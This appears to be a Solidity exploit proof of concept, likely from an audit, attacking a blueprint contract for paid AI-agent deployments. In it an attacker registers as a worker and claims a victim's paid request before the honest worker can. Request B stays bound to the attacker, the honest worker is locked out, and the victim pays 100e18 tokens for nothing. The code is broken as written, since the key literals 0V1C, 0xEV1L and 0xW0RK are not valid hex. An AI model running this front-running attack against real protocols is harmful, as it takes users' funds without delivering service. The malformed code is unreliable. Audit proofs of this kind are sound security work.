// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal legitWorker;
    address internal feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        victim = vm.addr(0V1C);
        attacker = vm.addr(0xEV1L);
        legitWorker = vm.addr(0xW0RK);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _paidRequest(bytes32 pid, string memory proposal) internal returns (bytes32 reqID) {
        vm.prank(victim);
        reqID = blueprint.createAgentWithToken(pid, proposal, address(0), "app.crestal.network", address(mockToken));
    }

    function _claimProbe(bytes32 pid, bytes32 reqID) internal returns (bool ok) {
        vm.prank(legitWorker);
        (ok,) = _probe("legitWorkerClaimsRequest", address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid, reqID)));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setupProtocol();

        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);

        // Legitimate flow: victim pays for agent A, legit worker claims it fine.
        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _paidRequest(pidA, "proposalA");
        bool okBefore = _claimProbe(pidA, reqA);
        assertTrue(okBefore, "probe before failed");

        // Victim pays for a second agent B.
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqB = _paidRequest(pidB, "proposalB");

        // Attacker registers as a worker and front-runs the claim of request B.
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("evil-pub-key");
        blueprint.submitDeploymentRequest(pidB, reqB);
        vm.stopPrank();

        // Request B is now permanently bound to the attacker who never submits proof.
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "not picked up");
        assertEq(w, attacker, "not bound to attacker");

        // Fresh legitimate claim of request B by the honest worker is now blocked.
        bool okAfter = _claimProbe(pidB, reqB);
        assertFalse(okAfter, "legit worker could still claim");

        // Victim paid 100e18 for agent B and will never receive service.
        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not pay for unserved request");
    }
}
```